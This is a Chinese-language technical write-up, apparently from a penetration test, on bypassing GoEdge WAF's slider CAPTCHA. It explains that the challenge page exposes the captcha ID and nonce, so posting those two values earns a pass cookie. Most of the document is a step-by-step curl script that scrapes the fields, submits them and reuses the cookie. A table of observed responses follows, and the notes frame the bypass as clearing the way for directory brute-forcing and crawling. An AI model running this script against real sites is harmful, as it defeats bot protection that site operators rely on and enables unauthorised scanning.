# GoEdge WAF 滑块验证码零交互绕过（无滑块位移数据即放行）

## 结论

GoEdge WAF 的 `/WAF/VERIFY/CAPTCHA` 挑战页**只有隐藏字段 `GOEDGE_WAF_CAPTCHA_ID`，没有任何滑块坐标/轨迹字段**；`nonce` 虽由 JS 在 `mouseup`/`touchend` 时动态 append 后自动提交，但其值在 HTML 里静态可见：

```html
<body><form method="POST" id="ui-form">
	<input type="hidden" name="GOEDGE_WAF_CAPTCHA_ID" value="c757f9270e77c51345d66ad681e58e59"/>
	 <div class="ui-input" id="input">
```

```js
(t=document.createElement("input")).setAttribute("name","nonce"),
t.setAttribute("type","hidden"),
t.setAttribute("value","432192478412739046"),
document.getElementById("ui-form").appendChild(t);
```

服务端判断条件实际退化为「页面令牌 + nonce（时间/随机数）」，滑块是否真的发生对它不可见。故直接 POST 两个字段即可通过。

## 复现（curl，全程同 cookie jar）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
T=https://TARGET
P=/admin

# 1) 无 cookie 触发挑战，取 location
curl -sk -D pa.h -o /dev/null -w '%{redirect_url}\n' -A "$UA" "$T$P"
# HTTP/2 307
# location: /WAF/VERIFY/CAPTCHA?info=<token>&from=%2Fadmin

# 2) 立刻抓验证页（必须同一 cookie jar，info 有时效）
LOC=$(curl -sk -D pa.h -o /dev/null -w '%{redirect_url}\n' -A "$UA" "$T$P")
curl -sk --compressed -c cj.txt -b cj.txt -A "$UA" "$LOC" -o cap.html -w '%{http_code} %{size_download}\n'
# 200 5900+  页面含隐藏域与 nonce 字面量

# 3) 静态提取
CID=$(grep -o 'GOEDGE_WAF_CAPTCHA_ID" value="[^"]*' cap.html | sed 's/.*value="//')
NONCE=$(grep -o 'setAttribute("value","[0-9]*")' cap.html | grep -o '[0-9]\{6,\}')
echo "CID=$CID NONCE=$NONCE"

# 4) 只提交这两个字段
curl -sk -c cj.txt -b cj.txt -A "$UA" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Referer: $T$P" \
  --data-urlencode "GOEDGE_WAF_CAPTCHA_ID=$CID" \
  --data-urlencode "nonce=$NONCE" \
  -D posth.txt -o /dev/null -w 'post=%{http_code} redir=%{redirect_url}\n' "$LOC"

# 5) 带 cookie 复验
curl -sk -b cj.txt -A "$UA" "$T$P" -o adm1.html -w 'code=%{http_code} size=%{size_download}\n'
```

## 成功判据（四态闭环）

| 步骤 | 期望 | 本次实测 |
|---|---|---|
| 无 cookie GET 受保护路径 | 307 → /WAF/VERIFY/CAPTCHA | `HTTP/2 307`, `location: /WAF/VERIFY/CAPTCHA?info=A0mOrhwf...&from=%2Fadmin`, `cf-cache-status: BYPASS` |
| 抓验证页 | 200，含隐藏域 | 200，`name="GOEDGE_WAF_CAPTCHA_ID" value="c757f9..."`，JS `setAttribute("value","432192478412739046")` |
| POST 两字段（无滑块数据） | 303 → /admin + 放行 cookie | `HTTP/2 303`, `location: /admin`, `set-cookie: ge_wc_1684=eGu/jCYnlbb+lbJivkLAcCR2Mg==; Path=/; Max-Age=600` |
| 带 cookie GET | 源站响应（不再是挑战） | `HTTP/2 404`，nginx 原生 404、无 `server` 头；不带 cookie 的对照为 307 |

只有第 3 步返回 303 且第 4 步**不再是 307/挑战页**，才算绕过成立；若第 3 步仍 200 回验证页，多半是 `info` 过期或换了 cookie jar。

## 注意 / 常见失败原因

- `/admin` 偶发 `520`（源站短时故障）：等 1~4 分钟或重试，别当判死。
- `info` 有时效，第 1、2 步需紧邻；中途换 cookie jar 会失败。
- 不 `--compressed` 时页面可能被压缩，grep 不到字段。
- 裸 curl 默认 UA 可能被再拦，用浏览器 UA。
- 放行 Cookie 形如 `ge_wc_<端口>`，`Max-Age=600`，且**未带 `Secure`/`HttpOnly`**（可被同站 XSS 读取）；到期后重跑一遍即可续。
- 换受保护路径只需替换 `info`/`from`，绕过逻辑不变；这是给目录爆破/爬虫开路的，不保证受保护路径本身存在（本例放行后 `/admin` 等仍是 nginx 404，真实后台在另一域名 `/p/` 前缀下）。